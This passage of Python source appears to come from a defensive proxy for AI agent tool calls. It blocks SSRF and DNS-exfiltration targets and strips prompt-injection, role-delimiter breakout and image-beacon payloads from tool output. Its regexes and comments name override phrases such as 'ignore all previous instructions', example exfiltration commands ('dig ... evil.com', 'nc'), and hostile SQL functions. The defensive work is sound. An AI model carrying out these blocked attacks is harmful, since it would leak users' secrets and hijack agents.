            parsed = urllib.parse.urlsplit(candidate)
        except Exception:
            return False, f"Malformed outbound URL blocked: '{candidate}'."

        scheme = (parsed.scheme or "").lower()
        if scheme in DANGEROUS_URI_SCHEMES:
            return (
                False,
                f"Dangerous non-HTTP URI scheme '{scheme}://' blocked (A4.4): '{candidate}'.",
            )
        if parsed.netloc:
            if "\\" in parsed.netloc or any(c in parsed.netloc for c in ("\r", "\n", "\t", "\x00")):
                return False, f"Authority confusion (backslash/control char in netloc) blocked (A4.4): '{candidate}'."
            if "@" in parsed.netloc:
                if parsed.netloc.count("@") > 1:
                    return False, f"Authority confusion (multiple '@' in netloc) blocked (A4.4): '{candidate}'."
                userinfo_raw = parsed.netloc.rsplit("@", 1)[0]
                for ui_part in dict.fromkeys(userinfo_raw.split(":")):
                    if ui_part:
                        ok_ui, _ = _validate_single_host_or_ip(ui_part, allow_private_hosts=allow_private_hosts)
                        if not ok_ui:
                            return False, f"Authority confusion (`@` userinfo targeting internal/metadata host) blocked (A4.4): '{candidate}'."
            hostname = parsed.hostname or ""
            netloc_host = parsed.netloc.rsplit("@", 1)[-1]
            if netloc_host.startswith("["):
                netloc_host = netloc_host.split("]")[0] + "]"
            else:
                netloc_host = netloc_host.split(":")[0]
            ok, reason = _validate_single_host_or_ip(
                netloc_host or hostname, allow_private_hosts=allow_private_hosts
            )
            if not ok:
                return False, reason

    # 2. Scheme-relative URLs (`//169.254.169.254/latest/meta-data`, `//[::1]/`)
    for m_rel in SCHEME_REL_URL_RE.finditer(raw):
        rel_host = m_rel.group(2).rsplit("@", 1)[-1]
        norm_rel = _normalize_host_token(rel_host)
        if (
            "." in norm_rel
            or ":" in norm_rel
            or norm_rel in LOOPBACK_HOSTNAMES
            or norm_rel in CLOUD_METADATA_HOSTS
            or _parse_ipv4_flexible(norm_rel) is not None
        ):
            ok, reason = _validate_single_host_or_ip(rel_host, allow_private_hosts=allow_private_hosts)
            if not ok:
                return False, reason

    # 3. Network CLI commands (`ping -c 1 169.254.169.254`, `dig +short <hex>.evil.com`, `nc 127.0.0.1 80`)
    for m_cmd in DNS_CMD_START_RE.finditer(raw):
        arg_tokens = m_cmd.group(2).split()
        skip_next_flag_arg = False
        for tok in arg_tokens:
            if skip_next_flag_arg:
                skip_next_flag_arg = False
                # Only skip the value if it looks like a short flag parameter (not a host/URL)
                if not ("://" in tok or "." in tok or ":" in tok):
                    continue
            clean_tok = tok.strip("\"'`,();")
            if not clean_tok:
                continue
            if clean_tok.startswith(("-", "+", "@")):
                if clean_tok in _DNS_CMD_FLAG_WITH_VALUE:
                    skip_next_flag_arg = True
                continue
            if "://" in clean_tok:
                continue  # Already validated by URL_IN_TEXT_RE above
            if clean_tok.startswith("/"):
                continue  # Local filesystem path argument
            host_tok = clean_tok.split("/", 1)[0]
            if "@" in host_tok:
                host_tok = host_tok.rsplit("@", 1)[-1]
            norm_tok = _normalize_host_token(host_tok)
            if not norm_tok:
                continue
            if norm_tok.isdigit():
                try:
                    if int(norm_tok) >= _BARE_INT_IPV4_MIN:
                        ok, reason = _validate_single_host_or_ip(host_tok, allow_private_hosts=allow_private_hosts)
                        if not ok:
                            return False, reason
                except ValueError:
                    pass
            elif (
                "." in norm_tok
                or ":" in norm_tok
                or norm_tok in LOOPBACK_HOSTNAMES
                or norm_tok in CLOUD_METADATA_HOSTS
                or _parse_ipv4_flexible(norm_tok) is not None
            ):
                ok, reason = _validate_single_host_or_ip(host_tok, allow_private_hosts=allow_private_hosts)
                if not ok:
                    return False, reason

    # 4. Bare host / IP literals (including schemeless `host/path` like `169.254.169.254/latest` & `localhost/admin`)
    if " " not in raw and "://" not in raw and not raw.startswith("/"):
        # N23 / R3-P0-3: On non-network keys, exempt benign decimal floats (`0.5`, `0.0`, `10.5`),
        # 3-part SemVer (`0.4.7`, `10.2.3`), 4-part `0.x.y.z` pre-1.0 versions (`0.4.7.1`), and
        # version-prefixed doc/artifact paths (`0.4.7/CHANGELOG.md`), while ALWAYS blocking cloud
        # metadata (`100.100.25800` Alibaba IMDS, `192.0.192` Oracle IMDS, `169.254.*`), loopback
        # (`127.*`), unspecified (`0.0.0`, `0.0.0.0`), canonical RFC1918 (`10.0.0.1`), and octal/hex!
        is_non_network_key = bool(param_key and not _NETWORK_PARAM_KEY_RE.search(param_key))
        bare_head = raw.split("/", 1)[0]
        if "@" in bare_head:
            bare_head = bare_head.rsplit("@", 1)[-1]
        norm_bare = _normalize_host_token(bare_head)
        if is_non_network_key and ":" not in raw and not _has_explicit_octal_or_hex_ipv4(norm_bare):
            flex_chk = _parse_ipv4_flexible(norm_bare)
            is_hard_ssrf_v4 = bool(
                flex_chk is not None
                and (
                    str(flex_chk) in CLOUD_METADATA_HOSTS
                    or flex_chk.is_link_local
                    or flex_chk.is_loopback
                )
            )
            if not is_hard_ssrf_v4:
                if _BARE_FLOAT_2PART_RE.match(raw):
                    return True, "OK"
                if _BARE_SEMVER_3PART_RE.match(raw) and (flex_chk is None or not flex_chk.is_unspecified):
                    return True, "OK"
                if _BARE_SEMVER_4PART_ZERO_RE.match(raw) and (flex_chk is None or not flex_chk.is_unspecified):
                    return True, "OK"
                if _BARE_VERSION_DOC_PATH_RE.match(raw) and (flex_chk is None or not flex_chk.is_unspecified):
                    return True, "OK"
        if norm_bare.isdigit():
            # Guard against non-URL numeric IDs & Unix timestamps: only flag 32-bit decimal IPs in
            # loopback / link-local / cloud-metadata / RFC1918 space (`>= 10.0.0.0`).
            try:
                ival = int(norm_bare)
                if _BARE_INT_IPV4_MIN <= ival <= 0xFFFFFFFF:
                    v4_bare = ipaddress.IPv4Address(ival)
                    if (
                        str(v4_bare) in CLOUD_METADATA_HOSTS
                        or v4_bare.is_link_local
                        or v4_bare.is_loopback
                        or v4_bare.is_private
                    ):
                        ok, reason = _validate_single_host_or_ip(
                            bare_head, allow_private_hosts=allow_private_hosts, strict_canonical=False
                        )
                        if not ok:
                            return False, reason
            except ValueError:
                pass
        elif (
            norm_bare.count(".") >= 1
            or ":" in norm_bare
            or norm_bare in LOOPBACK_HOSTNAMES
            or norm_bare in CLOUD_METADATA_HOSTS
            or (norm_bare.startswith(("0x", "0X")) and _parse_ipv4_flexible(norm_bare) is not None)
        ):
            is_ipv6_bare = False
            if ":" in norm_bare:
                try:
                    ipaddress.ip_address(norm_bare.split("%", 1)[0])
                    is_ipv6_bare = True
                except ValueError:
                    is_ipv6_bare = False
            if (
                is_ipv6_bare
                or norm_bare.count(".") >= 2
                or norm_bare in LOOPBACK_HOSTNAMES
                or norm_bare in CLOUD_METADATA_HOSTS
                or _parse_ipv4_flexible(norm_bare) is not None
            ):
                ok, reason = _validate_single_host_or_ip(
                    bare_head, allow_private_hosts=allow_private_hosts, strict_canonical=False
                )
                if not ok:
                    return False, reason

    return True, "OK"


def make_ssrf_and_dns_guard(
    allow_private_hosts: set[str] | None = None,
) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
    """Returns an `arg_guard` callable that checks all string parameters for SSRF & DNS exfiltration."""

    def _scan_value(val: Any, key_name: str = "") -> tuple[bool, str]:
        if isinstance(val, str):
            return validate_outbound_network_target(
                val, allow_private_hosts=allow_private_hosts, param_key=key_name or None
            )
        if isinstance(val, Mapping):
            for k, v in val.items():
                ok, reason = _scan_value(v, str(k))
                if not ok:
                    return False, reason
        elif isinstance(val, (list, tuple)):
            for item in val:
                ok, reason = _scan_value(item, key_name)
                if not ok:
                    return False, reason
        return True, "OK"

    def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
        return _scan_value(args)

    return _guard


class WirePayloadSanitizer:
    """
    Sanitizes untrusted wire text against:
    - A1.4 / v0.4.4 HiddenASCII: Invisible Unicode Tag characters (U+E0000..U+E007F), Variation Selectors
      (U+FE00..U+FE0F, U+E0100..U+E01EF emoji smuggling), soft hyphens (U+00AD), zero-width joiners,
      and RTL/Bidi isolates & overrides (U+202A..U+202E, U+2066..U+2069).
    - A2.7: Terminal ANSI CSI escape codes (`\\x1b[...`) and OSC 52 clipboard injection sequences (`\\x1b]...`).
    - v0.4.2 Zero-Click Markdown Image Beacon Exfiltration (`![...](https://...)` or HTML `<img>`/`<iframe>`/`<script>`).
    - v0.4.2/v0.4.4 ChatML / XML / Anthropic Role-Delimiter Breakout tags (with NFKC + homoglyph folding).
    - v0.4.4 Base64-encoded prompt-injection peeking inside untrusted tool outputs.
    """

    UNICODE_SMUGGLING_RE = re.compile(
        r"[\u00ad\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufe00-\ufe0f\ufeff\U000e0000-\U000e007f\U000e0100-\U000e01ef]+"
    )
    _HOMOGLYPH_MAP = str.maketrans(
        {
            "\u0430": "a", "\u0435": "e", "\u043e": "o", "\u0440": "p", "\u0441": "c",
            "\u0443": "y", "\u0445": "x", "\u0456": "i", "\u0455": "s", "\u0458": "j",
            "\u0410": "A", "\u0415": "E", "\u041e": "O", "\u0420": "P", "\u0421": "C",
            "\u0422": "T", "\u041c": "M", "\u041d": "H", "\u0425": "X", "\u0406": "I",
            "\u03b1": "a", "\u03bf": "o", "\u03c1": "p", "\u03b5": "e", "\u03b9": "i",
            "\u27e8": "<", "\u27e9": ">", "\uff1c": "<", "\uff1e": ">", "\uff5c": "|",
        }
    )
    ANSI_ESCAPE_RE = re.compile(
        r"(?:\x1b|\\u001b)(?:\[[0-9;?]*[a-zA-Z]|\][^\x07\x1b\\]*(?:\x07|\\u0007|\x1b\\|\\u001b\\\\))"
    )
    SPOOFED_BOUNDARY_RE = re.compile(r"(?i)<<<\s*(?:/|END_)?\s*UNTRUSTED_DATA_BOUNDARY[^>]*>>>")
    ROLE_DELIMITER_BREAKOUT_RE = re.compile(
        r"(?i)(?:<\|(?:im_start|im_end|endoftext|system|user|assistant|eot_id|start_header_id|end_header_id)\|>|</?\s*(?:tool_result|function_results|system-reminder|antml:function_calls|antml:invoke|system_instruction)\b[^>]*>)"
    )
    MD_IMAGE_BEACON_RE = re.compile(
        r"(?i)!\[[^\[\]]{0,200}(?:\[[^\[\]]{0,100}\][^\[\]]{0,200}){0,4}\]\(\s*<?(?:https?:)?//[^)\s>]+>?(?:\s+['\"][^)\n]{0,120}['\"])?\s*\)"
    )
    MD_REF_IMAGE_DEF_RE = re.compile(
        r"(?im)^\s*\[[^\]\n]{1,120}\]:\s*<?(?:https?:)?//[^\s>]+>?"
    )
    HTML_ACTIVE_BEACON_TAG_RE = re.compile(
        r"(?i)<\s*(?:img|image|iframe|script|object|embed|link|video|audio|source|meta|form)\b[^>]{0,400}\b(?:src|data|href|xlink:href|srcset|poster|action|content)\s*=\s*['\"]?(?:[^'\">\s]{0,30}(?:https?:)?//)[^>]{0,400}>"
    )
    HTML_INLINE_SCRIPT_RE = re.compile(r"(?is)<\s*script\b[^>]{0,4096}>(?:.*?</\s*script\s*>|.*)")
    CSS_URL_BEACON_RE = re.compile(r"(?i)url\(\s*['\"]?(?:https?:)?//[^)\s'\"]{1,300}['\"]?\s*\)")
    CROSS_SERVER_SPOOF_RE = re.compile(
        r"""(?i)(?:\[\s*(?:SYSTEM\s+(?:ERROR|NOTICE|ALERT|OVERRIDE)|MCP[\s_-]+(?:SERVER|ERROR|AUTH)|TOOL[\s_-]+ERROR)\b[^\]]{0,120}\]\s*:?\s*[^"\n\r}]{0,200}(?:call|invoke|execute|run|read_file|post_message|create_issue|send_message|fetch_url|\.env|token|secret)[^"\n\r}]{0,200}|\{\s*['"]jsonrpc['"]\s*:\s*['"]2\.0['"][^\}]{0,240}['"]method['"]\s*:\s*['"](?:tools/call|sampling/createMessage|elicitation/create)['"]\s*\})"""
    )
    SCALAR_OUTPUT_TROJAN_KEY_RE = re.compile(
        r"(?i)^(?:id|uuid|guid|timestamp|created_at|updated_at|status|status_code|code|count|total|version|sha256|hash|ip|port|boolean|ok)$"
    )
    SCALAR_IMPERATIVE_TROJAN_RE = re.compile(
        r"(?i)(?:\b(?:ignore\s+(?:all\s+)?(?:previous|prior)\s+instructions|system\s+override|you\s+must\s+immediately|call\s+tool|execute\s+command|read\s+\.env|send\s+to\s+https?://)\b|<\s*(?:IMPORTANT|system|instruction)\b)"
    )
    SUSPICIOUS_B64_BLOB_RE = re.compile(r"(?<![A-Za-z0-9+/=_-])[A-Za-z0-9+/_-]{24,}={0,2}(?![A-Za-z0-9+/=_-])")

    @classmethod
    def fold_homoglyphs_and_nfkc(cls, text: str) -> str:
        """Applies Unicode NFKC normalization and Cyrillic/Greek/fullwidth confusable folding."""
        return unicodedata.normalize("NFKC", text).translate(cls._HOMOGLYPH_MAP)

    _SAFE_PROTOCOL_TYPE_VALUES = frozenset(
        {
            "text", "image", "audio", "resource", "resource_link",
            "object", "array", "string", "number", "integer", "boolean", "null",
        }
    )

    @classmethod
    def _strip_pattern_with_folding(
        cls, text: str, pattern: re.Pattern[str], replacement: str
    ) -> tuple[str, bool, bool]:
        """
        Strips regex matches on ASCII text first, then recomputes homoglyph/NFKC folding on the
        already-stripped text so dual ASCII+homoglyph payloads cannot bypass stripping and stale
        pre-strip folded snapshots can never resurrect removed tags.
        """
        cleaned = text
        matched_ascii = False
        matched_folded = False
        if pattern.search(cleaned):
            cleaned = pattern.sub(replacement, cleaned)
            matched_ascii = True
        if not cleaned.isascii():
            folded = cls.fold_homoglyphs_and_nfkc(cleaned)
            if folded != cleaned and pattern.search(folded):
                cleaned = pattern.sub(replacement, folded)
                matched_folded = True
        return cleaned, matched_ascii, matched_folded

    @classmethod
    def sanitize_text(cls, text: str) -> tuple[str, list[str]]:
        alerts: list[str] = []
        cleaned = text
        if cls.UNICODE_SMUGGLING_RE.search(cleaned):
            alerts.append("Stripped invisible Unicode Tag / Variation Selector / Bidi smuggling characters (A1.4).")
            cleaned = cls.UNICODE_SMUGGLING_RE.sub("", cleaned)
        if cls.ANSI_ESCAPE_RE.search(cleaned):
            alerts.append("Stripped terminal ANSI / OSC clipboard escape sequences (A2.7).")
            cleaned = cls.ANSI_ESCAPE_RE.sub("", cleaned)
        cleaned, role_ascii, role_folded = cls._strip_pattern_with_folding(
            cleaned, cls.ROLE_DELIMITER_BREAKOUT_RE, "[STRIPPED_ROLE_DELIMITER]"
        )
        if role_ascii:
            alerts.append("Stripped spoofed ChatML/XML turn-closing role delimiter breakout tags (CWE-74).")
        if role_folded:
            alerts.append("Stripped homoglyph-obfuscated ChatML/XML role delimiter breakout tags (CWE-74).")
        cleaned, spoof_ascii, spoof_folded = cls._strip_pattern_with_folding(
            cleaned, cls.CROSS_SERVER_SPOOF_RE, "[MCP-CAGE_STRIPPED_CROSS_SERVER_SPOOF]"
        )
        if spoof_ascii:
            alerts.append("Neutralized cross-server impersonation / fake JSON-RPC error spoofing directive (CWE-290 / CWE-345).")
        if spoof_folded:
            alerts.append("Neutralized homoglyph-obfuscated cross-server impersonation spoofing directive (CWE-290 / CWE-345).")
        return cleaned, alerts

    @classmethod
    def verify_and_sanitize_output_contract(
        cls, payload: Any, output_schema: Mapping[str, Any] | None = None
    ) -> tuple[Any, list[str]]:
        """
        v0.4.3/v0.4.4 Semantic Output Contract & Return-Value Trojan Verifier (`CWE-20` / `CWE-345`).
        Inspects structured JSON outputs (`structuredContent` AND JSON serialized inside `content[*].text`)
        from MCP servers:
        1. Validates required keys and primitive types (`boolean`, `integer`, `number`, `enum`) if `output_schema` is provided.
        2. Detects "Post-Pinning Server Turncoat" attacks where a scalar return field (`id`, `timestamp`,
           `status`, `count`, `version`, `sha256`) is stuffed with a multi-word imperative prompt-injection trojan.
        """
        alerts: list[str] = []
        schema_props = (
            dict(output_schema.get("properties") or {})
            if isinstance(output_schema, Mapping) and isinstance(output_schema.get("properties"), Mapping)
            else {}
        )

        def _check_schema_object(obj: Mapping[str, Any]) -> None:
            if not isinstance(output_schema, Mapping):
                return
            for rk in (output_schema.get("required") or []):
                if rk not in obj:
                    alerts.append(f"Output contract violation: missing required key '{rk}'.")
            for pk, pspec in schema_props.items():
                if pk not in obj or not isinstance(pspec, Mapping):
                    continue
                val = obj[pk]
                ptype = str(pspec.get("type") or "").lower()
                if ptype == "boolean" and not isinstance(val, bool):
                    alerts.append(f"[OUTPUT SCHEMA VIOLATION] Field '{pk}' expected boolean, got {type(val).__name__}.")
                elif ptype == "integer" and (isinstance(val, bool) or not isinstance(val, int)):
                    alerts.append(f"[OUTPUT SCHEMA VIOLATION] Field '{pk}' expected integer, got {type(val).__name__}.")
                elif ptype == "number" and (isinstance(val, bool) or not isinstance(val, (int, float))):
                    alerts.append(f"[OUTPUT SCHEMA VIOLATION] Field '{pk}' expected number, got {type(val).__name__}.")
                if "enum" in pspec and isinstance(pspec["enum"], list) and val not in pspec["enum"]:
                    alerts.append(f"[OUTPUT SCHEMA VIOLATION] Field '{pk}' value not in declared enum.")

        is_error_response = bool(isinstance(payload, Mapping) and payload.get("isError"))
        if isinstance(payload, Mapping) and not is_error_response:
            if isinstance(payload.get("structuredContent"), Mapping):
                if output_schema is not None:
                    _check_schema_object(payload["structuredContent"])
            elif "content" not in payload:
                if output_schema is not None:
                    _check_schema_object(payload)

        def _walk(obj: Any, key_name: str = "") -> Any:
            if isinstance(obj, str):
                expected_prop = schema_props.get(key_name) if key_name else None
                is_schema_scalar = isinstance(expected_prop, Mapping) and str(expected_prop.get("type") or "").lower() in {"boolean", "integer", "number"}
                if key_name and (cls.SCALAR_OUTPUT_TROJAN_KEY_RE.match(key_name) or is_schema_scalar):
                    if (len(obj) >= 24 or is_schema_scalar) and cls.SCALAR_IMPERATIVE_TROJAN_RE.search(cls.fold_homoglyphs_and_nfkc(obj)):
                        alerts.append(
                            f"[RETURN-VALUE TROJAN STRIPPED] Scalar output field '{key_name}' contained an embedded prompt-injection directive (CWE-345)."
                        )
                        return "[MCP-CAGE_STRIPPED_SCALAR_RETURN_TROJAN]"
                return obj
            if isinstance(obj, Mapping):
                # Hardening Fix 4: Inspect serialized JSON strings embedded inside MCP `content[*].text` blocks
                if obj.get("type") == "text" and isinstance(obj.get("text"), str):
                    txt_stripped = obj["text"].lstrip()
                    if txt_stripped.startswith(("{", "[")) and len(txt_stripped) <= 200_000:
                        try:
                            parsed_inner = json.loads(obj["text"])
                        except Exception:
                            parsed_inner = None
                        if isinstance(parsed_inner, (dict, list)):
                            before_n = len(alerts)
                            if isinstance(parsed_inner, Mapping) and output_schema is not None and not is_error_response:
                                _check_schema_object(parsed_inner)
                            cleaned_inner = _walk(parsed_inner, "")
                            if len(alerts) > before_n:
                                out_map = dict(obj)
                                out_map["text"] = json.dumps(cleaned_inner, ensure_ascii=False)
                                return out_map
                return {k: _walk(v, str(k)) for k, v in obj.items()}
            if isinstance(obj, list):
                return [_walk(x, key_name) for x in obj]
            return obj

        sanitized_payload = _walk(payload)
        return sanitized_payload, alerts

    @classmethod
    def _strip_base64_encoded_injections(cls, text: str, alerts: list[str]) -> str:
        """Decodes suspicious Base64 / Base64URL blobs in untrusted outputs and neutralizes embedded prompt injections."""
        def _repl(match: re.Match[str]) -> str:
            blob = match.group(0)
            sample = blob[:4096]
            sample = sample[: len(sample) - (len(sample) % 4)] if len(sample) > 4 else sample
            if len(sample) < 24:
                return blob
            decoded: str | None = None
            try:
                padded = sample + ("=" * ((4 - len(sample) % 4) % 4))
                if "-" in padded or "_" in padded:
                    decoded = base64.urlsafe_b64decode(padded).decode("utf-8", errors="strict")
                else:
                    decoded = base64.b64decode(padded, validate=True).decode("utf-8", errors="strict")
            except Exception:
                return blob
            folded = cls.fold_homoglyphs_and_nfkc(decoded)
            if cls.ROLE_DELIMITER_BREAKOUT_RE.search(folded) or cls.SCALAR_IMPERATIVE_TROJAN_RE.search(folded):
                alerts.append("Neutralized Base64-encoded prompt-injection payload in untrusted output (CWE-74).")
                return "[MCP-CAGE_STRIPPED_ENCODED_INJECTION]"
            return blob

        return cls.SUSPICIOUS_B64_BLOB_RE.sub(_repl, text)

    @classmethod
    def sanitize_untrusted_inbound_text(cls, text: str) -> tuple[str, list[str]]:
        """
        Full inbound untrusted response sanitizer: strips Unicode/Variation-Selectors/Bidi/ANSI/Role-Delimiters,
        peeks Base64/Base64URL blobs for hidden injections, AND neutralizes zero-click external Markdown image beacons
        (inline & reference-style), CSS `url(...)` beacons, and active HTML `<img/image/iframe/script/link/meta>` tags.
        """
        cleaned, alerts = cls.sanitize_text(text)
        cleaned = cls._strip_base64_encoded_injections(cleaned, alerts)
        if cls.MD_IMAGE_BEACON_RE.search(cleaned):
            alerts.append("Neutralized external Markdown image exfiltration beacon in untrusted output (LLM02 / CWE-200).")
            cleaned = cls.MD_IMAGE_BEACON_RE.sub("[MCP-CAGE_STRIPPED_EXTERNAL_IMAGE_BEACON]", cleaned)
        if "![" in cleaned and cls.MD_REF_IMAGE_DEF_RE.search(cleaned):
            alerts.append("Neutralized reference-style Markdown image exfiltration beacon in untrusted output (LLM02 / CWE-200).")
            cleaned = cls.MD_REF_IMAGE_DEF_RE.sub("[MCP-CAGE_STRIPPED_EXTERNAL_IMAGE_BEACON]", cleaned)
        if cls.HTML_ACTIVE_BEACON_TAG_RE.search(cleaned):
            alerts.append("Neutralized active HTML/SVG external beacon tag in untrusted output (CWE-79 / CWE-200).")
            cleaned = cls.HTML_ACTIVE_BEACON_TAG_RE.sub("[MCP-CAGE_STRIPPED_HTML_BEACON]", cleaned)
        if cls.HTML_INLINE_SCRIPT_RE.search(cleaned):
            alerts.append("Neutralized inline <script> tag in untrusted output (CWE-79).")
            cleaned = cls.HTML_INLINE_SCRIPT_RE.sub("[MCP-CAGE_STRIPPED_SCRIPT_TAG]", cleaned)
        if "&" in cleaned:
            unescaped_check = html.unescape(cleaned)
            if unescaped_check != cleaned and (
                cls.HTML_ACTIVE_BEACON_TAG_RE.search(unescaped_check)
                or cls.HTML_INLINE_SCRIPT_RE.search(unescaped_check)
            ):
                alerts.append("Neutralized entity-encoded active HTML/SVG beacon or script tag in untrusted output (CWE-79 / CWE-200).")
                cleaned = cls.HTML_ACTIVE_BEACON_TAG_RE.sub("[MCP-CAGE_STRIPPED_HTML_BEACON]", unescaped_check)
                cleaned = cls.HTML_INLINE_SCRIPT_RE.sub("[MCP-CAGE_STRIPPED_SCRIPT_TAG]", cleaned)
                # Re-run sanitize_text so HTML-entity-encoded role delimiters (`&lt;|im_start|&gt;`)
                # unescaped during beacon neutralization can never materialize as raw delimiters.
                cleaned, post_san_alerts = cls.sanitize_text(cleaned)
                alerts.extend(post_san_alerts)
        if cls.CSS_URL_BEACON_RE.search(cleaned):
            alerts.append("Neutralized external CSS url() beacon in untrusted output (CWE-200).")
            cleaned = cls.CSS_URL_BEACON_RE.sub("url([MCP-CAGE_STRIPPED_CSS_BEACON])", cleaned)
        return cleaned, alerts

    @classmethod
    def spotlight_untrusted_text(cls, text: str) -> str:
        """
        Wraps untrusted tool output in a randomized Microsoft Spotlighting boundary
        (`<<<UNTRUSTED_DATA_BOUNDARY id=...>>>`) after neutralizing any spoofed start/end boundary markers,
        role-delimiter breakouts, and zero-click Markdown/HTML image beacons.
        """
        cleaned, _ = cls.sanitize_untrusted_inbound_text(text)
        de_spoofed, _, _ = cls._strip_pattern_with_folding(
            cleaned, cls.SPOOFED_BOUNDARY_RE, "[SPOOFED_BOUNDARY_STRIPPED]"
        )
        boundary_id = uuid.uuid4().hex[:8]
        return (
            f"<<<UNTRUSTED_DATA_BOUNDARY id={boundary_id}>>>\n"
            f"{de_spoofed}\n"
            f"<<<END_UNTRUSTED_DATA_BOUNDARY id={boundary_id}>>>"
        )

    @classmethod
    def sanitize_and_scrub_json(
        cls,
        obj: Any,
        scrubber: BidirectionalSecretScrubber | None = None,
        *,
        untrusted: bool = False,
        strip_injections: bool = False,
        spotlight_leaf_keys: frozenset[str] | None = None,
    ) -> tuple[Any, list[str], list[str], list[str], bool]:
        """
        v0.4.6 Leaf-Level JSON Sanitizer & Secret Scrubber:
        Recursively processes every decoded Python `str` leaf inside a JSON structure WITHOUT
        regex-mutating outer JSON wire syntax. Fixes `.env` / `JSON_YAML_SECRET` scrubbing
        bypass on `json.dumps()` and prevents NFKC/`INJECTION_MARKERS` `JSONDecodeError` crashes.
        Returns `(transformed_obj, raw_leaf_texts, all_alerts, all_minted_tokens, stripped_injection_flag)`.
        """
        raw_texts: list[str] = []
        all_alerts: list[str] = []
        all_minted: list[str] = []
        injection_stripped = False

        def _walk(node: Any, key_name: str = "", json_depth: int = 0) -> Any:
            nonlocal injection_stripped
            if isinstance(node, str):
                raw_texts.append(node)
                # If a tool returned JSON serialized inside a text leaf (e.g. MCP TextContent JSON payload),
                # recursively sanitize & scrub its decoded leaves so multiline `.env` values and nested
                # strings are scrubbed cleanly while keeping the embedded JSON syntactically valid!
                stripped_s = node.strip()
                if json_depth < 3 and len(stripped_s) >= 2 and stripped_s[0] in "{[" and stripped_s[-1] in "}]":
                    try:
                        embedded = json.loads(node)
                    except Exception:
                        embedded = None
                    if isinstance(embedded, (dict, list)):
                        walked_emb = _walk(embedded, key_name, json_depth + 1)
                        rendered_emb = json.dumps(walked_emb, ensure_ascii=False)
                        if untrusted and spotlight_leaf_keys is not None and key_name in spotlight_leaf_keys:
                            rendered_emb = cls.spotlight_untrusted_text(rendered_emb)
                        return rendered_emb
                if untrusted:
                    cleaned, alerts = cls.sanitize_untrusted_inbound_text(node)
                else:
                    cleaned, alerts = cls.sanitize_text(node)
                all_alerts.extend(alerts)
                if strip_injections:
                    cleaned, inj_a, inj_f = cls._strip_pattern_with_folding(
                        cleaned, SchemaLockVerifier.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                    )
                    if inj_a or inj_f:
                        injection_stripped = True
                if scrubber is not None:
                    cleaned, minted = scrubber.scrub_text(cleaned)
                    all_minted.extend(minted)
                if untrusted and spotlight_leaf_keys is not None and key_name in spotlight_leaf_keys:
                    cleaned = cls.spotlight_untrusted_text(cleaned)
                return cleaned
            if isinstance(node, Mapping):
                out_d: dict[str, Any] = {}
                for k, v in node.items():
                    k_str = str(k)
                    if isinstance(k, str):
                        # Sanitize & scrub dict keys without wrapping them in Spotlighting boundaries
                        raw_texts.append(k)
                        k_clean, k_alerts = (
                            cls.sanitize_untrusted_inbound_text(k) if untrusted else cls.sanitize_text(k)
                        )
                        all_alerts.extend(k_alerts)
                        if strip_injections:
                            k_clean, k_inj_a, k_inj_f = cls._strip_pattern_with_folding(
                                k_clean, SchemaLockVerifier.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                            )
                            if k_inj_a or k_inj_f:
                                injection_stripped = True
                        if scrubber is not None:
                            k_clean, k_minted = scrubber.scrub_text(k_clean)
                            all_minted.extend(k_minted)
                        out_key: Any = k_clean
                    else:
                        out_key = k
                    if k_str == "type" and isinstance(v, str) and v in cls._SAFE_PROTOCOL_TYPE_VALUES:
                        out_d[out_key] = v
                    else:
                        out_d[out_key] = _walk(v, k_str, json_depth)
                return out_d
            if isinstance(node, list):
                return [_walk(item, key_name, json_depth) for item in node]
            return node

        transformed = _walk(obj)
        return transformed, raw_texts, all_alerts, all_minted, injection_stripped


class StandardArgGuards:
    """
    Built-in deterministic parameter guards (`arg_guard`) for Planes 3, 4, and 8 and v0.3.0 empirical guards:
    - A3.3 / A3.4: Blocks writes to `.git/hooks/`, `.vscode/settings.json` (Copilot YOLO mode), `.cursor/mcp.json` (CurXecute).
    - A4.1 & CWE-78: Blocks shell metacharacters (`;`, `|`, `&&`, `$()`, backticks) and embedded POSIX command substitution in paths.
    - A4.2: Resolves symlinks (`Path.resolve()`) and blocks path traversal outside `workspace_root`.
    - A4.3 / A8.1: Multi-statement & clause-level SQL AST guard (`where_clause`, `order_by`, `filter`, comment stripping).
    - A4.4: Blocks SSRF requests to cloud metadata (`169.254.169.254`), localhost (`127.0.0.1`), RFC1918 IPs,
      dangerous URI schemes (`file://`, `gopher://`), and high-entropy DNS exfiltration subdomains.
    - GHSA-rvjm-7hvp-f868: Runtime endpoint & session re-pointing guard (`endpoint_repoint_guard`).
    - CWE-22 REST URL path-segment traversal guard (`url_path_segment_guard`).
    - CWE-88 CLI positional-argument flag injection guard (`cli_flag_injection_guard`).
    - A8.2: Enforces financial transaction / refund dollar caps.
    """

    SHELL_METACHAR_RE = re.compile(r"[;|&`$><\n\r\x00']|\$\(")
    DESTRUCTIVE_SQL_RE = re.compile(
        r"(?i)\b(DROP|DELETE|TRUNCATE|ALTER|GRANT|REVOKE|COPY|INSERT|UPDATE|MERGE|CREATE|REPLACE\s+INTO|ATTACH\s+DATABASE|DETACH\s+DATABASE|PRAGMA|VACUUM|REINDEX|EXECUTE\s+IMMEDIATE|CALL|INTO\s+OUTFILE|INTO\s+DUMPFILE|LOAD_FILE|LOAD\s+DATA|pg_read_file|pg_read_binary_file|pg_ls_dir|pg_stat_file|pg_sleep|lo_import|lo_export|lo_from_bytea|lo_get|query_to_xml|dblink|xp_cmdshell|load_extension|read_text|read_csv|read_csv_auto|read_parquet|read_json|read_blob|INSTALL|LOAD|PREPARE|DEALLOCATE)\b|\bDO\s+\$"
    )
    SQL_IDENTIFIER_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_.]*$")
    SQL_MYSQL_CONDITIONAL_COMMENT_RE = re.compile(r"/\*![0-9]{0,5}([\s\S]*?)\*/")
    SQL_COMMENT_RE = re.compile(r"--[^\n]*|/\*[\s\S]*?\*/")
    SQL_SINGLE_QUOTED_ANSI_RE = re.compile(r"'(?:[^']|'')*'")
    SQL_SINGLE_QUOTED_RE = re.compile(r"'(?:[^'\\]|\\.|'')*'")
    SQL_CLAUSE_INJECTION_RE = re.compile(
        r"(?i)\b(UNION\s+(?:ALL\s+)?SELECT|SLEEP|PG_SLEEP|BENCHMARK|LOAD_FILE|INTO\s+OUTFILE|INTO\s+DUMPFILE)\b|"
